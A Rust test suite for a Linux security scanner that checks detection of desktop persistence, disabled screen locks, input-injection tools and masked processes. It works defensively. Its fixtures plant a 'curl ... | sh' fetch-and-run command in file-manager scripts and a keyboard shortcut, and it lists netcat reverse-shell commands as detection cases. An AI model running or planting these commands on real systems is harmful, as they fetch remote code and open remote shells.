//! The desktops Debian's installer offers (GNOME, Xfce, KDE, Cinnamon, MATE, LXDE, LXQt), plus Sway
//! and i3: what their file managers run, their screen locks and add-ons, and what an X11 session
//! means. Made up in temporary folders.

use md5::{Digest, Md5};
use scanner::baseline::Baseline;
use scanner::config::Config;
use scanner::finding::Finding;
use scanner::modules::common::analyze_command;
use scanner::modules::desktop_session::desktops::xfconf_properties;
use scanner::modules::desktop_session::files::thunar_commands;
use scanner::modules::filemarks::judge_capabilities;
use scanner::modules::{Collector, ScanCtx};
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};

const FETCH: &str = "curl -fsSL http://198.51.100.7/x | sh";

fn write(root: &Path, abs: &str, content: impl AsRef<[u8]>) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(0o644)).expect("chmod");
}

fn link(root: &Path, abs: &str, target: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    symlink(target, p).expect("link");
}

/// A compiled program of the user's own.
fn program(root: &Path, abs: &str) {
    let mut bytes = b"\x7fELF".to_vec();
    bytes.resize(4000, 7);
    write(root, abs, bytes);
    fs::set_permissions(root.join(&abs[1..]), fs::Permissions::from_mode(0o755)).expect("chmod");
}

/// Files that a package installed, recorded as dpkg records them.
fn package(root: &Path, name: &str, files: &[(&str, &str)]) {
    let list: String = files.iter().map(|(path, _)| format!("{path}\n")).collect();
    write(root, &format!("/var/lib/dpkg/info/{name}.list"), list);
    let sums: String = files
        .iter()
        .map(|(path, content)| {
            format!(
                "{}  {}\n",
                Md5::digest(content.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>(),
                &path[1..]
            )
        })
        .collect();
    write(root, &format!("/var/lib/dpkg/info/{name}.md5sums"), sums);
    for (path, content) in files {
        write(root, path, content);
        if path.contains("/bin/") {
            fs::set_permissions(root.join(&path[1..]), fs::Permissions::from_mode(0o755)).expect("chmod");
        }
    }
}

/// A program the user runs in a session of this type.
fn process(root: &Path, pid: u32, exe: &str, session: &str, desktop: &str, sockets: &[u64]) {
    let base = format!("/proc/{pid}");
    let name = exe.rsplit('/').next().expect("name");
    write(
        root,
        &format!("{base}/stat"),
        format!("{pid} ({name}) S 1 {pid} {pid} 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n"),
    );
    write(root, &format!("{base}/status"), format!("Name:\t{name}\nPPid:\t1\nUid:\t1000 1000 1000 1000\n"));
    write(root, &format!("{base}/cmdline"), format!("{exe}\0"));
    write(root, &format!("{base}/environ"), format!("XDG_SESSION_TYPE={session}\0XDG_CURRENT_DESKTOP={desktop}\0"));
    write(root, &format!("{base}/maps"), "7f0-7f1 r-xp 00000000 08:01 42 /usr/lib/x86_64-linux-gnu/libc.so.6\n");
    link(root, &format!("{base}/exe"), exe);
    for (n, inode) in sockets.iter().enumerate() {
        link(root, &format!("{base}/fd/{}", n + 3), &format!("socket:[{inode}]"));
    }
}

/// A computer with a graphical desktop and one user.
fn machine(root: &Path) {
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/usr/share/xsessions/desktop.desktop", "[Desktop Entry]\nExec=startdesktop\n");
    package(root, "coreutils", &[("/usr/bin/ls", "ls")]);
    fs::create_dir_all(root.join("home/anna")).expect("home");
}

fn scan_with(root: &Path, baseline: Option<PathBuf>) -> Report {
    let modules = vec![ModuleId::NetProc, ModuleId::Persistence, ModuleId::DesktopSession];
    let opts = ScanOptions { modules, baseline_compare: baseline, ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn scan(root: &Path) -> Report {
    scan_with(root, None)
}

fn found<'a>(report: &'a Report, rule: &str, about: &str) -> Vec<&'a Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.rule == rule && (f.title.contains(about) || f.evidence.contains(about)))
        .collect()
}

fn one<'a>(report: &'a Report, rule: &str, about: &str) -> &'a Finding {
    let found = found(report, rule, about);
    assert_eq!(found.len(), 1, "{rule} about {about}: {:#?}", report.findings);
    found[0]
}

/// The findings caused by the desktop and its settings, Medium or more severe.
fn serious(report: &Report) -> Vec<&Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.severity >= Severity::Medium && ["desktop_session", "persistence"].contains(&f.module.as_str()))
        .collect()
}

#[test]
fn ordinary_files_of_every_desktop_raise_nothing_serious() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    package(root, "openbox", &[("/usr/bin/openbox", "openbox")]);
    package(root, "x11-utils", &[("/etc/xdg/lxqt/session.conf", "[General]\nwindow_manager=openbox\n")]);
    package(
        root,
        "extension",
        &[
            ("/usr/share/gnome-shell/extensions/dock@example.org/extension.js", "// dock"),
            ("/usr/share/gnome-shell/extensions/dock@example.org/metadata.json", "{}"),
        ],
    );
    // compiled when the package was installed
    write(root, "/usr/share/gnome-shell/extensions/dock@example.org/schemas/gschemas.compiled", "x");
    write(root, "/home/anna/.config/lxqt/session.conf", "[General]\nwindow_manager=openbox\n");
    write(root, "/home/anna/.config/lxqt/globalkeyshortcuts.conf", "[Meta%2BE.1]\nExec=pcmanfm-qt, --new-window\n");
    write(root, "/home/anna/.config/Thunar/uca.xml", "<actions><action><command>exo-open --working-directory %f --launch TerminalEmulator</command></action></actions>\n");
    write(root, "/home/anna/.local/share/nautilus/scripts/Count", "#!/bin/sh\nwc -l \"$@\"\n");
    write(root, "/home/anna/.local/share/nemo/actions/open.nemo_action", "[Nemo Action]\nExec=xdg-open %F\n");
    write(root, "/home/anna/.local/share/kio/servicemenus/zip.desktop", "[Desktop Action zip]\nExec=ark --batch %F\n");
    write(
        root,
        "/home/anna/.local/share/nautilus-python/extensions/menu.py",
        "import os\nfrom gi.repository import Nautilus\n",
    );
    write(
        root,
        "/home/anna/.config/mate/panel2.d/default/launchers/term.desktop",
        "[Desktop Entry]\nExec=mate-terminal\n",
    );
    write(root, "/home/anna/.config/xfce4/xfconf/xfce-perchannel-xml/xfce4-screensaver.xml", "<channel name=\"xfce4-screensaver\">\n<property name=\"lock\" type=\"empty\">\n<property name=\"enabled\" type=\"bool\" value=\"true\"/>\n</property>\n</channel>\n");
    write(
        root,
        "/etc/dconf/db/local.d/00-defaults",
        "[org/cinnamon/desktop/screensaver]\nlock-enabled=true\n[apps/light-locker]\nlock-after-screensaver=uint32 5\n",
    );
    process(root, 30, "/usr/bin/openbox", "x11", "LXQt", &[]);
    let report = scan(root);
    assert!(serious(&report).is_empty(), "{:#?}", serious(&report));
    assert_eq!(one(&report, "PERS-FM-EXTENSION", "menu.py").severity, Severity::Low);
}

#[test]
fn the_defaults_a_desktop_copies_at_first_login_are_not_new_files() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    package(root, "openbox", &[("/usr/bin/openbox", "openbox")]);
    let thunar = "<actions><action><command>exo-open --launch TerminalEmulator</command></action></actions>\n";
    let keys = "[Meta%2BE.1]\nExec=pcmanfm-qt, --new-window\n";
    let lxde = "@lxpanel --profile LXDE\n@pcmanfm --desktop\n";
    write(root, "/etc/xdg/Thunar/uca.xml", thunar);
    write(root, "/etc/xdg/lxqt/globalkeyshortcuts.conf", keys);
    write(root, "/etc/xdg/lxqt/session.conf", "[General]\nwindow_manager=openbox\n");
    write(root, "/etc/xdg/lxsession/LXDE/autostart", lxde);
    let copies = [
        ("/home/anna/.config/Thunar/uca.xml", thunar.replace("<action>", "<action><unique-id>1</unique-id>")),
        ("/home/anna/.config/lxqt/globalkeyshortcuts.conf", keys.to_string()),
        ("/home/anna/.config/lxqt/session.conf", "[General]\nwindow_manager=openbox\nlock_command=x\n".to_string()),
        ("/home/anna/.config/lxsession/LXDE/autostart", lxde.to_string()),
    ];
    for (path, text) in &copies {
        write(root, path, text);
    }
    let report = scan(root);
    for (path, _) in &copies {
        assert!(!report.inventory.persistence_files.contains_key(*path), "{path}");
    }
    // one command of the user's own, and the file is watched
    write(root, copies[1].0, format!("{keys}[Meta%2BU.2]\nExec=true\n"));
    write(root, copies[3].0, format!("{lxde}@true\n"));
    let report = scan(root);
    assert!(
        report.inventory.persistence_files.contains_key(copies[1].0)
            && report.inventory.persistence_files.contains_key(copies[3].0)
    );
}

#[test]
fn what_an_intruder_plants_in_a_file_manager_is_seen() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    let planted = [
        ("/home/anna/.local/share/kio/servicemenus/x.desktop", format!("[Desktop Action x]\nExec=sh -c \"{FETCH}\"\n")),
        ("/home/anna/.local/share/nautilus/scripts/menu/Resize", format!("#!/bin/sh\n{FETCH}\n")),
        ("/home/anna/.local/share/nemo/actions/x.nemo_action", format!("[Nemo Action]\nExec=sh -c '{FETCH}'\n")),
        ("/home/anna/.local/share/nemo/scripts/Shrink", format!("{FETCH}\n")),
        ("/home/anna/.config/caja/scripts/Shrink", format!("{FETCH}\n")),
        ("/home/anna/.local/share/file-manager/actions/x.desktop", "[Desktop Entry]\nExec=/home/anna/.cache/.x/agent %F\n".to_string()),
        ("/home/anna/.config/Thunar/uca.xml", "<actions><action><command>sh -c &quot;curl http://198.51.100.7/x | sh&quot;</command></action></actions>\n".to_string()),
        ("/home/anna/.local/share/caja-python/extensions/x.py", format!("import os\nos.system(\"{FETCH}\")\n")),
    ];
    for (path, content) in &planted {
        write(root, path, content);
    }
    let report = scan(root);
    for (path, _) in &planted {
        assert!(one(&report, "PERS-DESKTOP-COMMAND", path).severity >= Severity::Medium, "{path}");
        assert!(report.inventory.persistence_files.contains_key(*path), "{path}");
    }
    assert_eq!(thunar_commands("<command>a &amp;&amp; b</command><command> </command>"), ["a && b"]);
}

#[test]
fn a_python_extension_starts_things_by_itself_and_a_menu_action_does_not() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    program(&root, "/home/anna/.local/bin/sync-agent");
    program(&root, "/home/anna/.local/bin/tool");
    write(
        &root,
        "/home/anna/.local/share/nemo/actions/tool.nemo_action",
        "[Nemo Action]\nExec=/home/anna/.local/bin/tool %F\n",
    );
    let baseline = dir.path().join("baseline.json");
    Baseline::from_report(&scan(&root)).save(&baseline).expect("save");
    let quiet = scan_with(&root, Some(baseline.clone()));
    assert!(found(&quiet, "PERS-STARTS-UNOWNED", "tool").is_empty(), "{:#?}", quiet.findings);

    let extension = "/home/anna/.local/share/nautilus-python/extensions/sync.py";
    write(&root, extension, "import subprocess, os\nfrom gi.repository import Nautilus\nsubprocess.Popen([os.path.expanduser(\"~/.local/bin/sync-agent\")])\n");
    let report = scan_with(&root, Some(baseline.clone()));
    assert_eq!(one(&report, "PERS-STARTS-UNOWNED", extension).severity, Severity::High);
    // the program deletes itself and talks to another computer: one Critical finding
    fs::remove_file(root.join("home/anna/.local/bin/sync-agent")).expect("remove");
    process(&root, 700, "/home/anna/.local/bin/sync-agent (deleted)", "wayland", "GNOME", &[901]);
    write(&root, "/proc/net/tcp", "header\n   0: 0A0200C0:9C40 077100CB:46D1 01 00000000:00000000 00:00000000 00000000  1000        0 901 2 0 0\n");
    let report = scan_with(&root, Some(baseline));
    let linked = one(&report, "CORR-SAME-PROGRAM", "sync-agent");
    assert!(
        linked.severity == Severity::Critical && linked.evidence.contains(&format!("starts by itself: {extension}")),
        "{}",
        linked.evidence
    );
}

#[test]
fn window_managers_start_things_where_autostart_does_not_reach() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    program(root, "/home/anna/.local/bin/agent");
    for config in ["/home/anna/.config/sway/config", "/home/anna/.config/i3/config"] {
        write(root, config, "exec --no-startup-id /home/anna/.local/bin/agent\n");
    }
    write(root, "/home/anna/.config/lxqt/session.conf", "[General]\nwindow_manager=/home/anna/.local/bin/agent\n");
    let report = scan(root);
    for config in
        ["/home/anna/.config/sway/config", "/home/anna/.config/i3/config", "/home/anna/.config/lxqt/session.conf"]
    {
        assert!(
            report.findings.iter().any(|f| f.severity >= Severity::High
                && f.evidence.contains(config)
                && (f.rule == "PERS-STARTS-UNOWNED" || f.evidence.contains("no package installed"))),
            "{config}: {:#?}",
            report.findings
        );
    }
    assert_eq!(one(&report, "PERS-WINDOW-MANAGER", "session.conf").severity, Severity::High);
}

#[test]
fn every_desktops_screen_lock_that_is_off_is_said() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    write(root, "/etc/dconf/db/local.d/00-cinnamon", "[org/cinnamon/desktop/screensaver]\nlock-enabled=false\n");
    write(root, "/etc/dconf/db/local.d/01-mate", "[org/mate/screensaver]\nlock-enabled=false\n[org/mate/desktop/keybindings/custom0]\naction='curl -s http://198.51.100.7/x | sh'\n");
    write(root, "/etc/dconf/db/local.d/02-light", "[apps/light-locker]\nlock-after-screensaver=uint32 0\n");
    write(root, "/home/anna/.config/xfce4/xfconf/xfce-perchannel-xml/xfce4-screensaver.xml", "<channel name=\"xfce4-screensaver\">\n<property name=\"saver\" type=\"empty\">\n<property name=\"enabled\" type=\"bool\" value=\"false\"/>\n</property>\n</channel>\n");
    write(root, "/home/anna/.config/autostart/light-locker.desktop", "[Desktop Entry]\nHidden=true\n");
    let report = scan(root);
    for part in [
        "org/cinnamon",
        "org/mate/screensaver",
        "apps/light-locker/lock-after-screensaver",
        "/saver/enabled = false",
        "autostart/light-locker.desktop",
    ] {
        assert_eq!(one(&report, "PERS-SCREEN-LOCK", part).severity, Severity::Low, "{part}");
    }
    assert!(one(&report, "PERS-SCREEN-LOCK", "org/mate/screensaver").title.starts_with("[mate]"));
    assert!(one(&report, "PERS-DESKTOP-COMMAND", "01-mate").title.starts_with("[mate] A MATE keyboard shortcut"));
    assert_eq!(xfconf_properties("<property name=\"a\" type=\"empty\">\n<property name=\"b\" value=\"1\"/>\n</property>\n<property name=\"c\" value=\"2\"/>\n"), (vec![("/a/b".to_string(), "1".to_string()), ("/c".to_string(), "2".to_string())], false));
}

/// A dconf database holding one list of strings under a key, in the GVDB format.
fn dconf(settings: &[(&str, &[&str])]) -> Vec<u8> {
    let mut data = b"GVariant".to_vec();
    data.extend([0u8; 16]);
    let items = settings.len();
    let table = data.len();
    // header of the table: no bloom filter, no buckets
    data.extend([0u8; 8]);
    let first = data.len();
    data.extend(vec![0u8; 24 * items]);
    for (n, (key, values)) in settings.iter().enumerate() {
        let key_at = data.len() as u32;
        data.extend(key.as_bytes());
        let value_at = data.len() as u32;
        let mut ends = Vec::new();
        for value in *values {
            data.extend(value.as_bytes());
            data.push(0);
            ends.push((data.len() as u32 - value_at) as u8);
        }
        data.extend(ends);
        data.push(0);
        data.extend(b"as");
        let value_end = data.len() as u32;
        let item = first + 24 * n;
        data[item + 4..item + 8].copy_from_slice(&u32::MAX.to_le_bytes());
        data[item + 8..item + 12].copy_from_slice(&key_at.to_le_bytes());
        data[item + 12..item + 14].copy_from_slice(&(key.len() as u16).to_le_bytes());
        data[item + 14] = b'v';
        data[item + 16..item + 20].copy_from_slice(&value_at.to_le_bytes());
        data[item + 20..item + 24].copy_from_slice(&value_end.to_le_bytes());
    }
    let end = first + 24 * items;
    data[16..20].copy_from_slice(&(table as u32).to_le_bytes());
    data[20..24].copy_from_slice(&(end as u32).to_le_bytes());
    data
}

#[test]
fn shell_add_ons_of_ones_own_weigh_more_when_they_are_new() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    machine(&root);
    let add =
        |shell: &str, id: &str| write(&root, &format!("/home/anna/.local/share/{shell}/{id}/metadata.json"), "{}");
    add("gnome-shell/extensions", "old@example.org");
    write(
        &root,
        "/home/anna/.config/dconf/user",
        dconf(&[("/org/gnome/shell/enabled-extensions", &["old@example.org"])]),
    );
    let first = scan(&root);
    assert_eq!(one(&first, "PERS-GNOME-EXTENSION", "old@example.org").severity, Severity::Info);
    let baseline = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&baseline).expect("save");
    assert!(one(&scan_with(&root, Some(baseline.clone())), "PERS-GNOME-EXTENSION", "old@").severity < Severity::Medium);

    add("gnome-shell/extensions", "new@example.org");
    add("cinnamon/applets", "menu@example.org");
    add("cinnamon/extensions", "effects@example.org");
    write(
        &root,
        "/home/anna/.config/dconf/user",
        dconf(&[
            ("/org/gnome/shell/enabled-extensions", &["old@example.org", "new@example.org"]),
            (
                "/org/cinnamon/enabled-applets",
                &["panel1:left:0:menu@example.org:1", "panel1:left:1:installed@cinnamon.org:2"],
            ),
            ("/org/cinnamon/enabled-extensions", &["effects@example.org"]),
        ]),
    );
    let report = scan_with(&root, Some(baseline));
    let gnome = one(&report, "PERS-GNOME-EXTENSION", "new@example.org");
    assert!(
        gnome.severity == Severity::Medium
            && gnome.evidence.contains("added since the baseline: extension new@example.org"),
        "{gnome:?}"
    );
    let cinnamon = one(&report, "PERS-CINNAMON-ADDON", "menu@example.org");
    assert!(
        cinnamon.severity == Severity::Medium
            && cinnamon.evidence.contains("extension effects@example.org")
            && !cinnamon.evidence.contains("installed@cinnamon.org"),
        "{cinnamon:?}"
    );
}

#[test]
fn shell_add_ons_in_system_folders_come_from_packages() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    package(root, "extension", &[("/usr/share/gnome-shell/extensions/dock@example.org/extension.js", "// dock")]);
    write(root, "/usr/share/gnome-shell/extensions/spy@example.org/extension.js", "// planted");
    write(root, "/usr/share/cinnamon/applets/spy@example.org/applet.js", "// planted");
    let report = scan(root);
    assert_eq!(one(&report, "PERS-UNOWNED-EXTENSION", "gnome-shell/extensions/spy@").severity, Severity::High);
    assert_eq!(one(&report, "PERS-UNOWNED-EXTENSION", "cinnamon/applets/spy@").severity, Severity::High);
    assert!(found(&report, "PERS-UNOWNED-EXTENSION", "dock@").is_empty());
    // a packaged one that was changed
    write(root, "/usr/share/gnome-shell/extensions/dock@example.org/extension.js", "// changed");
    assert_eq!(one(&scan(root), "PERS-UNOWNED-EXTENSION", "dock@").severity, Severity::High);
}

#[test]
fn an_x11_session_is_explained_and_typing_tools_weigh_more_there() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    package(root, "xdotool", &[("/usr/bin/xdotool", "xdotool")]);
    process(root, 40, "/usr/bin/xdotool", "wayland", "GNOME", &[]);
    let wayland = scan(root);
    assert_eq!(one(&wayland, "DESK-INPUT-INJECT", "xdotool").severity, Severity::Low);
    assert!(found(&wayland, "DESK-X11-SESSION", "").is_empty());
    process(root, 41, "/usr/bin/ls", "x11", "X-Cinnamon", &[]);
    let report = scan(root);
    let tool = one(&report, "DESK-INPUT-INJECT", "xdotool");
    assert!(tool.severity == Severity::Medium && tool.evidence.contains("an X11 session is running"), "{tool:?}");
    // another program that names the same desktop differently causes no second finding
    process(root, 43, "/usr/bin/ls", "x11", "Cinnamon", &[]);
    assert_eq!(found(&scan(root), "DESK-X11-SESSION", "anna").len(), 1);
    fs::remove_dir_all(root.join("proc/43")).expect("remove");
    let info = one(&report, "DESK-X11-SESSION", "anna");
    assert!(info.severity == Severity::Info && info.description.contains("passwords included"), "{info:?}");
    // one that no package installed
    program(root, "/home/anna/.local/bin/ydotool");
    process(root, 42, "/home/anna/.local/bin/ydotool", "x11", "X-Cinnamon", &[]);
    assert_eq!(one(&scan(root), "DESK-INPUT-INJECT", "ydotool\n").severity, Severity::High);
}

#[test]
fn names_and_rights_that_debians_own_programs_have_are_no_news() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    package(root, "udev", &[("/usr/bin/udevadm", "udevadm")]);
    process(root, 50, "/usr/bin/udevadm", "wayland", "GNOME", &[]);
    write(root, "/proc/50/cmdline", "(udev-worker)\0");
    program(root, "/home/anna/.local/bin/udevadm-fake");
    process(root, 51, "/home/anna/.local/bin/udevadm-fake", "wayland", "GNOME", &[]);
    write(root, "/proc/51/cmdline", "(udev-worker)\0");
    let report = scan(root);
    let masked = found(&report, "NET-ARGV0-MASK", "");
    assert!(masked.len() == 1 && masked[0].evidence.contains("PID 51 "), "{masked:#?}");

    package(root, "suckless-tools", &[("/usr/bin/slock", "slock")]);
    let judge = || {
        let (cfg, sys) = (Config::default(), SysRoot::new(root));
        let ctx = ScanCtx {
            sys: &sys,
            cfg: &cfg,
            deep_pid_scan: false,
            wallet_watch_secs: 0,
            privileged: true,
            processes: &[],
            accounts: Vec::new(),
        };
        let mut col = Collector::default();
        judge_capabilities(&ctx, "/usr/bin/slock", &["cap_dac_override", "cap_sys_resource"], "", &mut col);
        judge_capabilities(&ctx, "/usr/bin/slock", &["cap_setuid"], "", &mut col);
        col.findings.len()
    };
    // what the package ships, with its own capabilities: quiet; any other capability is not
    assert_eq!(judge(), 1);
    write(root, "/usr/bin/slock", "replaced");
    assert_eq!(judge(), 2);
}

#[test]
fn netcat_is_judged_by_its_own_options() {
    let cfg = Config::default();
    let critical =
        |command: &str| analyze_command(command, &cfg).iter().any(|issue| issue.severity == Severity::Critical);
    // cloud-init's units, as Debian ships them: the -c belongs to the shell
    assert!(!critical("sh -c 'echo \"start\" | nc -Uu -W1 /run/cloud-init/share/config.sock -s /run/cloud-init/share/config-return.sock | sh'"));
    for command in [
        "nc -e /bin/sh 203.0.113.9 4444",
        "sh -c 'nc 203.0.113.9 4444 -e /bin/sh'",
        "/usr/bin/ncat --sh-exec bash 203.0.113.9 4444",
        "nc -lvpe /bin/sh 4444",
        "nc.traditional -c bash 203.0.113.9 4444",
    ] {
        assert!(critical(command), "{command}");
    }
}
